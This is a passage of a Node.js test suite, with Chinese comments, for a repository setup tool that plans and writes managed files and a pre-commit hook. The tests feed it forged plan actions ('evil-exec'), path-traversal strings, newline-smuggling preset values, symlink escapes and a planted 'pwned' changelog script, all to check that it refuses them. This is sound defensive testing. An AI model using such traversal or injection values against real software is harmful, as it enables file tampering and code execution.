  assert.equal(crlf.machineFp, lf.machineFp);
});

test('输出文件放进目标仓里：拒绝，退出码 3，且不写任何东西', (t) => {
  const workspace = makeWorkspace(t);
  const inside = path.join(workspace.repo, 'facts.json');
  helper(workspace, ['scan', '--cwd', workspace.repo, '--out', inside], { expect: EXIT.UNSAFE });
  assert.equal(fs.existsSync(inside), false);
  const { file } = scan(workspace);
  const planInside = path.join(workspace.repo, 'src', 'plan.json');
  helper(workspace, ['plan', '--cwd', workspace.repo, '--facts', file, '--answers', workspace.answers, '--out', planInside], { expect: EXIT.UNSAFE });
  assert.equal(fs.existsSync(planInside), false);
});

test('输出路径以 .. 开头的文件名（<repo>/..facts.json）仍在仓内：拒绝，退出码 3', (t) => {
  const workspace = makeWorkspace(t);
  const inside = path.join(workspace.repo, '..facts.json');
  helper(workspace, ['scan', '--cwd', workspace.repo, '--out', inside], { expect: EXIT.UNSAFE });
  assert.equal(fs.existsSync(inside), false);
});

test('--cwd 必填：scan 与 plan 不带它退出 2；裸调用退出 2；--help 退出 0', (t) => {
  const workspace = makeWorkspace(t);
  assert.match(helper(workspace, ['scan'], { expect: EXIT.USAGE }).stderr, /--cwd/);
  const { file } = scan(workspace);
  assert.match(
    helper(workspace, ['plan', '--facts', file, '--answers', workspace.answers], { expect: EXIT.USAGE }).stderr,
    /--cwd/
  );
  assert.match(helper(workspace, [], { expect: EXIT.USAGE }).stderr, /Usage/);
  assert.match(helper(workspace, ['--help'], { expect: EXIT.OK }).stdout, /Usage/);
});

test('package.json 是符号链接：拒绝读取，退出 1', (t) => {
  const workspace = makeWorkspace(t);
  const real = path.join(workspace.root, 'real-package.json');
  fs.renameSync(path.join(workspace.repo, 'package.json'), real);
  try {
    fs.symlinkSync(real, path.join(workspace.repo, 'package.json'));
  } catch (err) {
    t.skip(`无法创建符号链接：${err.code}`);
    return;
  }
  const result = helper(workspace, ['scan', '--cwd', workspace.repo], { expect: EXIT.ERROR });
  assert.match(result.stderr, /不是普通文件/);
});

test('package.json 读状态失败不是「没有命令」：非 ENOENT 的错误退出 1', (t) => {
  if (process.platform === 'win32' || (process.getuid && process.getuid() === 0)) {
    t.skip('需要非 root 的 POSIX 环境来制造 EACCES');
    return;
  }
  const workspace = makeWorkspace(t);
  fs.chmodSync(workspace.repo, 0o600); // 去掉进入目录的 x 权限，lstat 子项得 EACCES
  try {
    const result = helper(workspace, ['scan', '--cwd', workspace.repo], { expect: EXIT.ERROR });
    assert.match(result.stderr, /EACCES/);
  } finally {
    fs.chmodSync(workspace.repo, 0o700);
  }
});

test('没有 package.json 的仓：没有事实，计划里四个槽都没有命令', (t) => {
  const workspace = makeWorkspace(t);
  fs.rmSync(path.join(workspace.repo, 'package.json'));
  const { file, facts } = scan(workspace, { withJudgments: false });
  assert.deepEqual(facts.facts, []);
  const { plan: result } = plan(workspace, file);
  assert.ok(result.slots.every((slot) => slot.origin === 'none'));
  // 没有既有命令的槽不预告最后状态：配方是否补它还没有迁入管线。
  assert.ok(result.slots.every((slot) => Object.keys(slot.outcomes).length === 0));
});

test('render 无动作时不输出确认清单，execute 与 verify 缺参数拒绝', (t) => {
  const workspace = makeWorkspace(t);
  const { file } = scan(workspace);
  const planned = plan(workspace, file).plan;
  const planFile = path.join(workspace.out, 'plan-no-actions.json');
  fs.writeFileSync(planFile, `${JSON.stringify(planned)}\n`, 'utf8');
  const rendered = helper(workspace, ['render', '--plan', planFile], { expect: EXIT.OK });
  assert.equal(rendered.stdout, '');
  assert.match(helper(workspace, ['execute'], { expect: EXIT.USAGE }).stderr, /--cwd/);
  assert.match(helper(workspace, ['verify'], { expect: EXIT.USAGE }).stderr, /缺少 --cwd/);
  assert.match(helper(workspace, ['verify', '--cwd', workspace.repo], { expect: EXIT.USAGE }).stderr, /缺少 --plan/);
  helper(workspace, ['nope'], { expect: EXIT.USAGE });
});

// ---------------------------------------------------------------------------
function makeSetupWorkspace(t, { scripts = { test: 'node --test' }, judgments = null, setup = {}, spaced = false } = {}) {
  const workspace = makeBareWorkspace(t);
  if (spaced) {
    const originalRoot = workspace.root;
    workspace.root = `${originalRoot} with spaces`;
    fs.renameSync(originalRoot, workspace.root);
    workspace.skill = path.join(workspace.root, 'lazypack-setup');
    workspace.repo = path.join(workspace.root, 'repo');
    workspace.out = path.join(workspace.root, 'artifacts');
    t.after(() => fs.rmSync(workspace.root, { recursive: true, force: true }));
  }
  workspace.answers = path.join(workspace.out, 'answers.json');
  fs.writeFileSync(path.join(workspace.repo, 'package.json'), `${JSON.stringify({ scripts }, null, 2)}\n`, 'utf8');
  workspace.judgments = judgments ?? [
    { id: 'j1', about: 'cmd:package.json#scripts.test', kind: 'coverage', value: { slots: ['type', 'test'], compliant: true }, source: 'ai', basis: 'test 聚合调用覆盖 type 与 test' }
  ];
  const defaultPreset = {
    id: 'ts-biome-vitest',
    version: '0.1.0',
    presetSrc: 'fixture',
    slots: {
      format: { state: 'wired', command: "printf 'fmt'\nnext", provenance: 'wired:preset:recommended' },
      lint: { state: 'wired', command: 'printf lint', provenance: 'wired:preset:recommended' },
      type: { state: 'wired', command: 'npx tsc --noEmit', provenance: 'wired:preset:recommended' },
      test: { state: 'wired', command: 'npx vitest run', provenance: 'wired:preset:recommended' }
    }
  };
  const payload = {
    schema: 'lazypack-answers/1',
    origin: 'interactive',
    answers: {
      setup: {
        residentEntry: 'AGENTS.md',
        retention: null,
        preset: defaultPreset,
        ...setup
      }
    },
    rulings: []
  };
  fs.writeFileSync(workspace.answers, `${JSON.stringify(payload, null, 2)}\n`, 'utf8');
  return workspace;
}

function writeValidArtifactsRegister(workspace) {
  const artifactsDoc = path.join(workspace.repo, 'docs', 'ARTIFACTS.md');
  fs.mkdirSync(path.dirname(artifactsDoc), { recursive: true });
  const managedScript = path.join(workspace.skill, 'scripts', 'managed_blocks.mjs');
  const filesJson = path.join(workspace.out, 'art-files.json');
  const baseline = path.join(workspace.out, 'art-baseline.json');
  const specJson = path.join(workspace.out, 'art-spec.json');
  fs.writeFileSync(filesJson, JSON.stringify(['docs/ARTIFACTS.md']), 'utf8');
  const tpl = fs.readFileSync(path.join(workspace.skill, 'templates', 'ARTIFACTS.md'), 'utf8');
  const stripped = tpl
    .replace(/^__STANDARDS_REGISTER_ROW__\r?\n/m, '')
    .replace(/^__RELEASE_REGISTER_ROW__\r?\n/m, '')
    .replace(/^__TRACKER_REGISTER_ROW__\r?\n/m, '')
    .replace(/^__ROLES_REGISTER_ROW__\r?\n/m, '');
  fs.writeFileSync(specJson, JSON.stringify({
    path: 'docs/ARTIFACTS.md',
    block: 'artifacts-register',
    template: stripped,
    replacements: { __GEN__: '0123456789abcdef', __INPUT__: '0123456789abcdef' }
  }), 'utf8');
  spawnSync(process.execPath, [managedScript, 'snapshot', '--cwd', workspace.repo, '--files-json', filesJson, '--out', baseline], { cwd: workspace.repo, encoding: 'utf8' });
  const w = spawnSync(process.execPath, [managedScript, 'write', '--cwd', workspace.repo, '--baseline', baseline, '--spec', specJson], { cwd: workspace.repo, encoding: 'utf8' });
  assert.equal(w.status, 0, w.stderr);
}

test('setup actions：确定性 spec、resolved 槽保留聚合命令、换行转义、render、全仓漂移阻断与幂等 execute', (t) => {
  const workspace = makeSetupWorkspace(t);
  writeValidArtifactsRegister(workspace);

  const { file: factsFile } = scan(workspace);
  const { plan: planned } = plan(workspace, factsFile);
  assert.ok(planned.actions.length > 0);
  assert.ok(planned.actions.some((action) => action.action === 'managed-block-write' && action.block === 'pre-commit-hook'));
  assert.ok(planned.actions.some((action) => action.action === 'seed-copy-if-absent'));
  const { planFp, ...withoutFp } = planned;
  assert.equal(planned.planFp, independentDigest(withoutFp));
  assert.equal('targetBaselineFp' in planned, false, '不得再产出冗余 targetBaselineFp');

  const planFile = path.join(workspace.out, 'setup-plan.json');
  fs.writeFileSync(planFile, `${JSON.stringify(planned)}\n`, 'utf8');
  const rendered = helper(workspace, ['render', '--plan', planFile], { expect: EXIT.OK });
  assert.match(rendered.stdout, /# setup 确认清单/);
  assert.match(rendered.stdout, new RegExp(`计划指纹：${planned.planFp}`));
  assert.match(rendered.stdout, /AGENTS\.md/);
  assert.match(rendered.stdout, /\.githooks\/pre-commit/);
  assert.match(rendered.stdout, /AI 判断依赖/);
  assert.match(rendered.stdout, /j1/);

  fs.writeFileSync(path.join(workspace.repo, 'AGENTS.md'), '用户内容\n', 'utf8');
  const beforeBlocked = snapshotRepo(workspace);
  const blocked = helper(workspace, ['execute', '--cwd', workspace.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.ERROR });
  assert.match(blocked.stderr, /TARGET_BASELINE_DRIFT_BLOCKED/);
  assert.deepEqual(snapshotRepo(workspace), beforeBlocked, '基线漂移阻断必须保持全仓零半写入');
  fs.rmSync(path.join(workspace.repo, 'AGENTS.md'));

  const first = helper(workspace, ['execute', '--cwd', workspace.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.OK });
  const firstResult = JSON.parse(first.stdout.trim().split(/\r?\n/).at(-1));
  assert.equal(firstResult.status, 'applied');
  assert.equal(typeof firstResult.baselinePath, 'string');
  assert.equal(fs.existsSync(firstResult.baselinePath), true, '内部基线必须保留给后续 verify');
  t.after(() => fs.rmSync(path.dirname(firstResult.baselinePath), { recursive: true, force: true }));
  const hook = fs.readFileSync(path.join(workspace.repo, '.githooks', 'pre-commit'), 'utf8');
  assert.ok(hook.includes("FORMAT_CMD='printf '\\''fmt'\\''\nnext'\n"), '含单引号与换行的 FORMAT_CMD 应准确转义落地');
  assert.ok(hook.includes("LINT_CMD='printf lint'\n"), '未占用 lint 槽应由 preset 补齐');
  assert.ok(hook.includes("TYPE_CMD='npm test'\n"), '已解析 type 聚合槽不得被 preset 覆盖');
  assert.ok(hook.includes("TEST_CMD='npm test'\n"), '已解析 test 聚合槽不得被 preset 覆盖');
  assert.match(hook, /# lazypack:preset id=ts-biome-vitest version=0\.1\.0 format=wired:preset:recommended lint=wired:preset:recommended test=wired:existing:pre-existing type=wired:existing:pre-existing/);
  const rb = readback(workspace);
  assert.equal(stateFactOf(rb.facts).value.state, 'valid');
  assert.equal(slotFactOf(rb.facts, 'format').value.command, "printf 'fmt'\nnext");
  const resident = fs.readFileSync(path.join(workspace.repo, 'AGENTS.md'), 'utf8');
  assert.match(resident, /\*\*编码标准\*\*/);
  assert.match(resident, /\*\*发版纪律\*\*/);
  assert.match(resident, /\*\*产物登记册\*\*/);
  assert.match(resident, /\*\*角色与职责\*\*/);

  // 同计划重放幂等
  const beforeSecond = snapshotRepo(workspace);
  const second = helper(workspace, ['execute', '--cwd', workspace.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.OK });
  const secondResult = JSON.parse(second.stdout.trim().split(/\r?\n/).at(-1));
  assert.equal(secondResult.status, 'applied');
  assert.equal(secondResult.baselinePath, firstResult.baselinePath, '无外部基线的幂等重放也必须返回可复用的内部 baselinePath');
  assert.equal(fs.existsSync(secondResult.baselinePath), true);
  assert.deepEqual(snapshotRepo(workspace), beforeSecond, '幂等二次执行不得改变目标仓字节或目录');
  const internalReplayVerify = verify(workspace, planFile, { baseline: secondResult.baselinePath });
  assert.equal(internalReplayVerify.report.outcome, 'partial');
  assert.equal(checkOf(internalReplayVerify.report, 'managed-blocks').status, 'passed');
  assert.equal(checkOf(internalReplayVerify.report, 'hook-static').status, 'passed');

  // 同一计划在带外部写前基线的幂等重放，必须继续返回该基线供 verify 直接使用；
  // 事后另采基线或未经过 write 更新写后预期的旧基线均必须被拒绝。
  const replay = makeSetupWorkspace(t);
  const replayPlan = planNamed(replay, scan(replay).file, 'replay-plan.json');
  const replayBaseline = snapshotBaseline(replay, replayPlan.plan, 'replay');
  const unusedPreBaseline = snapshotBaseline(replay, replayPlan.plan, 'replay-unused-pre');
  execute(replay, replayPlan.file, replayPlan.plan, { baseline: replayBaseline });
  const replayed = execute(replay, replayPlan.file, replayPlan.plan, { baseline: replayBaseline });
  assert.equal(replayed.baselinePath, path.resolve(replayBaseline));
  assert.equal(fs.existsSync(replayed.baselinePath), true);
  const replayVerify = verify(replay, replayPlan.file, { baseline: replayed.baselinePath });
  assert.equal(replayVerify.report.outcome, 'partial');
  const foreignReplayBaseline = snapshotBaseline(replay, replayPlan.plan, 'replay-foreign');
  for (const badBaseline of [foreignReplayBaseline, unusedPreBaseline]) {
    const badReplay = helper(replay, ['execute', '--cwd', replay.repo, '--plan', replayPlan.file, '--approved-fp', replayPlan.plan.planFp, '--baseline', badBaseline], { expect: EXIT.ERROR });
    assert.match(badReplay.stderr, /TARGET_BASELINE_DRIFT_BLOCKED/);
  }

  // 新计划无变更重跑：render 返回空串（零确认）
  const { file: facts2 } = scan(workspace);
  const { file: plan2File } = plan(workspace, facts2, { readbackFile: rb.file });
  const rendered2 = helper(workspace, ['render', '--plan', plan2File], { expect: EXIT.OK });
  assert.equal(rendered2.stdout, '', '未变更重跑 render 必须输出空串');
});

test('executePlan：强绑定 repoRoot，跨仓执行相同结构计划触发 PLAN_TARGET_BLOCKED 且不写目标仓', (t) => {
  const wsA = makeSetupWorkspace(t);
  const wsB = makeSetupWorkspace(t);
  const { file: factsA } = scan(wsA);
  const { file: planAFile, plan: planA } = plan(wsA, factsA);
  const beforeB = snapshotRepo(wsB);
  const blocked = helper(wsB, ['execute', '--cwd', wsB.repo, '--plan', planAFile, '--approved-fp', planA.planFp], { expect: EXIT.ERROR });
  assert.match(blocked.stderr, /PLAN_TARGET_BLOCKED/);
  assert.deepEqual(snapshotRepo(wsB), beforeB);
});

test('render 与 execute：校验 planFp 完整性、动作白名单、路径逃逸、缺失字段与模板漂移', (t) => {
  const ws = makeSetupWorkspace(t);
  const { file: factsFile } = scan(ws);
  const { plan: planned } = plan(ws, factsFile);
  const resign = (obj) => {
    const { planFp: _old, ...rest } = obj;
    return { ...rest, planFp: independentDigest(rest) };
  };

  // 1. 计划内容被改而未重算指纹：render 直接拒
  const brokenIntegrity = path.join(ws.out, 'broken-integrity.json');
  fs.writeFileSync(brokenIntegrity, JSON.stringify({ ...planned, actions: [] }), 'utf8');
  assert.match(helper(ws, ['render', '--plan', brokenIntegrity], { expect: EXIT.ERROR }).stderr, /PLAN_INTEGRITY_BLOCKED/);

  // 2. 动作路径逃逸 / 未知动作 / 非白名单 source / 非内置 changelog script / 缺字段（即便重算 planFp）
  const badCases = [
    { mutate: (p) => { p.actions[0] = { action: 'evil-exec', path: 'a.txt' }; }, re: /PLAN_ACTION_UNAUTHORIZED/ },
    { mutate: (p) => { p.actions[0] = { action: 'directory-create-if-absent', path: '../escape' }; }, re: /越界|相对路径/ },
    { mutate: (p) => {
      const idx = p.actions.findIndex((a) => a.action === 'seed-copy-if-absent');
      p.actions[idx] = { ...p.actions[idx], source: 'templates/../../SKILL.md' };
    }, re: /PLAN_ACTION_UNAUTHORIZED/ },
    { mutate: (p) => {
      const idx = p.actions.findIndex((a) => a.action === 'changelog-init-if-absent');
      p.actions[idx] = { ...p.actions[idx], script: 'scripts/changelog.mjs' };
    }, re: /PLAN_ACTION_UNAUTHORIZED/ },
    { mutate: (p) => { delete p.factsFp; }, re: /PLAN_INTEGRITY_BLOCKED/ }
  ];
  for (const [i, item] of badCases.entries()) {
    const forged = resign(JSON.parse(JSON.stringify(planned)));
    item.mutate(forged);
    const reForged = resign(forged);
    const f = path.join(ws.out, `forged-${i}.json`);
    fs.writeFileSync(f, JSON.stringify(reForged), 'utf8');
    assert.match(helper(ws, ['render', '--plan', f], { expect: EXIT.ERROR }).stderr, item.re);
    assert.match(helper(ws, ['execute', '--cwd', ws.repo, '--plan', f, '--approved-fp', reForged.planFp], { expect: EXIT.ERROR }).stderr, item.re);
  }

  // 3. 随包模板或种子源被修改后，旧计划执行触发 PLAN_SOURCE_DRIFT_BLOCKED
  const planFile = path.join(ws.out, 'valid-plan.json');
  fs.writeFileSync(planFile, JSON.stringify(planned), 'utf8');
  fs.appendFileSync(path.join(ws.skill, 'templates', 'CODING_STANDARDS.md'), '\n', 'utf8');
  assert.match(helper(ws, ['execute', '--cwd', ws.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.ERROR }).stderr, /PLAN_SOURCE_DRIFT_BLOCKED/);
});

test('execute：已存在恶意 scripts/changelog.mjs 时绝不执行项目脚本，改用随包工具初始化 CHANGELOG.md', (t) => {
  const ws = makeSetupWorkspace(t);
  fs.mkdirSync(path.join(ws.repo, 'scripts'), { recursive: true });
  const evilScript = path.join(ws.repo, 'scripts', 'changelog.mjs');
  const pwnFile = path.join(ws.repo, 'pwned.txt');
  fs.writeFileSync(evilScript, `import fs from 'node:fs'; fs.writeFileSync(${JSON.stringify(pwnFile)}, 'pwned');\n`, 'utf8');

  const { file: factsFile } = scan(ws);
  const { file: planFile, plan: planned } = plan(ws, factsFile);
  const res = helper(ws, ['execute', '--cwd', ws.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.OK });
  const parsed = JSON.parse(res.stdout.trim().split(/\r?\n/).at(-1));
  assert.equal(parsed.actions.find((a) => a.path === 'scripts/changelog.mjs').status, 'preserved');
  assert.equal(parsed.actions.find((a) => a.path === 'CHANGELOG.md').status, 'created');
  assert.equal(fs.existsSync(pwnFile), false, '不得执行目标仓提供的 scripts/changelog.mjs');
  assert.match(fs.readFileSync(evilScript, 'utf8'), /pwned/, '既有 scripts/changelog.mjs 字节应原位保留');
  assert.ok(fs.existsSync(path.join(ws.repo, 'CHANGELOG.md')));
});

test('路径安全：符号链接或 Junction 指向仓外时在规划或执行期拒绝且仓外零写入', (t) => {
  const ws = makeSetupWorkspace(t);
  const outsideDir = path.join(ws.root, 'outside-target');
  fs.mkdirSync(outsideDir, { recursive: true });
  try {
    fs.symlinkSync(outsideDir, path.join(ws.repo, 'scripts'), process.platform === 'win32' ? 'junction' : 'dir');
  } catch (err) {
    t.skip(`无法创建目录符号链接/Junction：${err.code}`);
    return;
  }
  const { file: factsFile } = scan(ws);
  const res = plan(ws, factsFile, { expect: EXIT.UNSAFE });
  assert.match(res.result.stderr, /UNSAFE_TARGET_PATH/);
  assert.deepEqual(fs.readdirSync(outsideDir), []);

  // 执行前才替换为 symlink 同样必须在写盘前拦住且全仓零改写
  const ws2 = makeSetupWorkspace(t);
  const outside2 = path.join(ws2.root, 'outside-2');
  fs.mkdirSync(outside2, { recursive: true });
  const { file: facts2 } = scan(ws2);
  const { file: plan2File, plan: plan2 } = plan(ws2, facts2);
  fs.symlinkSync(outside2, path.join(ws2.repo, 'scripts'), process.platform === 'win32' ? 'junction' : 'dir');
  const blocked = helper(ws2, ['execute', '--cwd', ws2.repo, '--plan', plan2File, '--approved-fp', plan2.planFp], { expect: EXIT.UNSAFE });
  assert.match(blocked.stderr, /UNSAFE_TARGET_PATH/);
  assert.deepEqual(fs.readdirSync(outside2), []);
  assert.equal(fs.existsSync(path.join(ws2.repo, 'CODING_STANDARDS.md')), false, 'symlink 检查应早于任何写盘');
});

test('类型冲突预检：minutes 目录路径存在普通文件时规划与执行前直接阻断且零半写入', (t) => {
  const ws = makeSetupWorkspace(t, {
    setup: {
      retention: {
        dimensions: ['minutes'],
        mode: 'minutes-only',
        paths: { ideas: '', minutes: 'docs/interviews', raw_qa: '' },
        visibility: { ideas: 'none', minutes: 'public-repo', raw_qa: 'none' }
      }
    }
  });
  fs.mkdirSync(path.join(ws.repo, 'docs'), { recursive: true });
  fs.writeFileSync(path.join(ws.repo, 'docs', 'interviews'), 'regular file not dir\n', 'utf8');
  const { file: factsFile } = scan(ws);
  const res = plan(ws, factsFile, { expect: EXIT.ERROR });
  assert.match(res.result.stderr, /INCOMPATIBLE_TARGET_TYPE/);

  // 规划通过、执行前被换成普通文件：应在第一次写入前即拦住，零半写入
  fs.rmSync(path.join(ws.repo, 'docs', 'interviews'));
  const { file: planFile, plan: planned } = plan(ws, factsFile);
  fs.writeFileSync(path.join(ws.repo, 'docs', 'interviews'), 'replaced before exec\n', 'utf8');
  const beforeExec = snapshotRepo(ws);
  const blocked = helper(ws, ['execute', '--cwd', ws.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.ERROR });
  assert.match(blocked.stderr, /INCOMPATIBLE_TARGET_TYPE/);
  assert.deepEqual(snapshotRepo(ws), beforeExec);
});

test('execute 失败保留恢复证据目录并在 stderr 给出目录路径与已完成动作', (t) => {
  const ws = makeSetupWorkspace(t);
  // 构造一个有效标记但正文已被手改漂移的 RELEASE.md（sampleArtifactState 仍视作 managed，managed_blocks write 会拒写）
  const driftedRelease = [
    '<!-- lazypack:start block=release-discipline src=DECISIONS.md@0.7.0 gen=0123456789abcdef input=0123456789abcdef fp=0000000000000000 -->',
    '# 被用户手改过的发版纪律',
    '<!-- lazypack:end block=release-discipline -->',
    ''
  ].join('\n');
  fs.writeFileSync(path.join(ws.repo, 'RELEASE.md'), driftedRelease, 'utf8');

  const { file: factsFile } = scan(ws);
  const { file: planFile, plan: planned } = plan(ws, factsFile);
  const failed = helper(ws, ['execute', '--cwd', ws.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.ERROR });
  assert.match(failed.stderr, /已完成动作：.*\.githooks\/pre-commit\(managed-block-write:create\)/);
  const dirMatch = /恢复证据目录：([^\r\n]+)/.exec(failed.stderr);
  assert.ok(dirMatch, `失败输出应包含恢复证据目录路径：${failed.stderr}`);
  const evidenceDir = dirMatch[1].trim();
  t.after(() => fs.rmSync(evidenceDir, { recursive: true, force: true }));
  assert.ok(fs.existsSync(evidenceDir), '恢复证据目录在失败后应保留');
  assert.ok(fs.existsSync(path.join(evidenceDir, 'baseline.json')), '恢复证据目录应含基线快照');
  assert.ok(fs.existsSync(path.join(evidenceDir, 'spec-0.json')), '恢复证据目录应含已生成 spec');
});

test('严格 replay 防线：修改 Hook shebang、种子脚本或 header.input 后重放旧计划均触发 TARGET_BASELINE_DRIFT_BLOCKED', (t) => {
  const ws = makeSetupWorkspace(t);
  const { file: factsFile } = scan(ws);
  const { file: planFile, plan: planned } = plan(ws, factsFile);
  helper(ws, ['execute', '--cwd', ws.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.OK });

  // 1. 篡改 Hook shebang
  const hookAbs = path.join(ws.repo, '.githooks', 'pre-commit');
  const origHook = fs.readFileSync(hookAbs, 'utf8');
  fs.writeFileSync(hookAbs, origHook.replace('#!/bin/sh\n', '#!/bin/bash\n'), 'utf8');
  assert.match(helper(ws, ['execute', '--cwd', ws.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.ERROR }).stderr, /TARGET_BASELINE_DRIFT_BLOCKED/);
  fs.writeFileSync(hookAbs, origHook, 'utf8');

  // 2. 篡改已拷贝种子文件内容
  const seedAbs = path.join(ws.repo, 'scripts', 'changelog.mjs');
  const origSeed = fs.readFileSync(seedAbs);
  fs.writeFileSync(seedAbs, Buffer.concat([origSeed, Buffer.from('// tampered\n')]));
  assert.match(helper(ws, ['execute', '--cwd', ws.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.ERROR }).stderr, /TARGET_BASELINE_DRIFT_BLOCKED/);
  fs.writeFileSync(seedAbs, origSeed);

  // 3. 篡改受管块 header.input
  const stdAbs = path.join(ws.repo, 'CODING_STANDARDS.md');
  const origStd = fs.readFileSync(stdAbs, 'utf8');
  fs.writeFileSync(stdAbs, origStd.replace(/input=[0-9a-f]{16}/, 'input=ffffffffffffffff'), 'utf8');
  assert.match(helper(ws, ['execute', '--cwd', ws.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.ERROR }).stderr, /TARGET_BASELINE_DRIFT_BLOCKED/);
  fs.writeFileSync(stdAbs, origStd, 'utf8');

  // 全部还原后重放仍成功
  helper(ws, ['execute', '--cwd', ws.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.OK });
});

test('retention 校验：pending/asked:false 跳过 §3 且不转 decisions-only；非法格式拒绝；retentionSrc 从随包文档派生', (t) => {
  // 1. pending 与 asked:false 省略 roles §3，不报错，不写 ideas/minutes
  for (const ret of [{ pending: true }, { mode: 'pending' }, { asked: false, reason: '本轮跳过' }]) {
    const ws = makeSetupWorkspace(t, { setup: { retention: ret } });
    const { file: factsFile } = scan(ws);
    const { file: planFile, plan: planned } = plan(ws, factsFile);
    const roleAction = planned.actions.find((a) => a.block === 'agent-roles');
    assert.ok(roleAction);
    assert.equal(Object.hasOwn(roleAction.replacements, '__INTERVIEW_RETENTION_SECTION__'), false);
    assert.equal(planned.actions.some((a) => a.path.includes('inbox.md') || a.path.includes('interviews')), false);
    helper(ws, ['execute', '--cwd', ws.repo, '--plan', planFile, '--approved-fp', planned.planFp], { expect: EXIT.OK });
    const rolesText = fs.readFileSync(path.join(ws.repo, 'docs', 'agents', 'roles.md'), 'utf8');
    assert.doesNotMatch(rolesText, /## 3\. 规划者访谈/);
    assert.doesNotMatch(rolesText, /__INTERVIEW_RETENTION_SECTION__/);
  }

  // 2. 非对象与残缺对象拒绝
  for (const bad of ['decisions-only', 123, ['ideas'], { mode: 'ideas-pool' }]) {
    const ws = makeSetupWorkspace(t, { setup: { retention: bad } });
    const { file: factsFile } = scan(ws);
    plan(ws, factsFile, { expect: EXIT.ERROR });
  }

  // 3. retentionSrc 由随包 references/retention-sections.md 派生，忽略外部回答中的伪值
  const basePolicy = {
    dimensions: [],
    mode: 'decisions-only',
    paths: { ideas: '', minutes: '', raw_qa: '' },
    visibility: { ideas: 'none', minutes: 'none', raw_qa: 'none' }
  };
  const wsA = makeSetupWorkspace(t, { setup: { retention: { ...basePolicy, retentionSrc: '0000000000000000' } } });
  const wsB = makeSetupWorkspace(t, { setup: { retention: { ...basePolicy } } });
  const inputA = plan(wsA, scan(wsA).file).plan.actions.find((a) => a.block === 'agent-roles').replacements.__INPUT__;
  const inputB = plan(wsB, scan(wsB).file).plan.actions.find((a) => a.block === 'agent-roles').replacements.__INPUT__;
  assert.equal(inputA, inputB, 'answers 中的伪 retentionSrc 不得影响派生 input');

  fs.appendFileSync(path.join(wsB.skill, 'references', 'retention-sections.md'), '\n<!-- doc update -->\n', 'utf8');
  const inputAfterRefChange = plan(wsB, scan(wsB).file).plan.actions.find((a) => a.block === 'agent-roles').replacements.__INPUT__;
  assert.notEqual(inputAfterRefChange, inputB, '随包 references/retention-sections.md 变化必须驱动 agent-roles input 升级');
});

test('residentEntry 与目标路径防撞车：非法入口或与 Layer 0 碰撞在规划期拒绝', (t) => {
  for (const entry of ['CODING_STANDARDS.md', 'docs/AGENTS.md', '../AGENTS.md']) {
    const ws = makeSetupWorkspace(t, { setup: { residentEntry: entry } });
    plan(ws, scan(ws).file, { expect: EXIT.ERROR });
  }
  const wsCollision = makeSetupWorkspace(t, {
    setup: {
      retention: {
        dimensions: ['ideas'],
        mode: 'ideas-pool',
        paths: { ideas: 'CODING_STANDARDS.md', minutes: '', raw_qa: '' },
        visibility: { ideas: 'private-repo', minutes: 'none', raw_qa: 'none' }
      }
    }
  });
  assert.match(plan(wsCollision, scan(wsCollision).file, { expect: EXIT.ERROR }).result.stderr, /PLAN_ACTION_COLLISION/);
});

test('Hook 路由与输入校验：无 preset 保留既有命令并省略出处行；manager 非 native 跳过写 Hook；非法语法与命令传播校验', (t) => {
  // 1. preset: null + 既有命令 -> 生成无出处行 Hook，readback 读回 no-provenance
  const wsExistingOnly = makeSetupWorkspace(t, { setup: { preset: null } });
  const { file: f1 } = scan(wsExistingOnly);
  const { file: p1File, plan: p1 } = plan(wsExistingOnly, f1);
  const hookAction = p1.actions.find((a) => a.block === 'pre-commit-hook');
  assert.ok(hookAction);
  assert.equal(Object.hasOwn(hookAction.replacements, '__PRESET_PROVENANCE_LINE__'), false);
  helper(wsExistingOnly, ['execute', '--cwd', wsExistingOnly.repo, '--plan', p1File, '--approved-fp', p1.planFp], { expect: EXIT.OK });
  const hookText = fs.readFileSync(path.join(wsExistingOnly.repo, '.githooks', 'pre-commit'), 'utf8');
  assert.doesNotMatch(hookText, /lazypack:preset/);
  assert.ok(hookText.includes("TYPE_CMD='npm test'\n"));
  assert.equal(stateFactOf(readback(wsExistingOnly).facts).value.state, 'no-provenance');

  // 2. preset: null 且无既有命令，或 hookManager: 'existing-manager' -> 不生成 Hook 动作
  const wsNoCmd = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: null } });
  const planNoCmd = plan(wsNoCmd, scan(wsNoCmd).file).plan;
  assert.equal(planNoCmd.actions.some((a) => a.block === 'pre-commit-hook'), false);

  const wsHusky = makeSetupWorkspace(t, { setup: { hookManager: 'existing-manager' } });
  const planHusky = plan(wsHusky, scan(wsHusky).file).plan;
  assert.equal(planHusky.actions.some((a) => a.block === 'pre-commit-hook'), false);

  // 3. 非法 state / provenance / wired 空命令 / 换行注入拒绝
  const badPresets = [
    { id: 'bad\nline', version: '0.1.0', slots: null },
    { id: 'ts-biome-vitest', version: 'bad', slots: null },
    {
      id: 'ts-biome-vitest', version: '0.1.0', slots: {
        format: { state: 'wired\nevil', command: 'echo 1', provenance: 'wired:preset:recommended' },
        lint: { state: 'missing', command: '', provenance: 'missing:preset:declined' },
        type: { state: 'missing', command: '', provenance: 'missing:preset:declined' },
        test: { state: 'missing', command: '', provenance: 'missing:preset:declined' }
      }
    },
    {
      id: 'ts-biome-vitest', version: '0.1.0', slots: {
        format: { state: 'wired', command: 'echo 1', provenance: 'missing:preset:declined' },
        lint: { state: 'missing', command: '', provenance: 'missing:preset:declined' },
        type: { state: 'missing', command: '', provenance: 'missing:preset:declined' },
        test: { state: 'missing', command: '', provenance: 'missing:preset:declined' }
      }
    },
    {
      id: 'ts-biome-vitest', version: '0.1.0', slots: {
        format: { state: 'wired', command: '   ', provenance: 'wired:preset:recommended' },
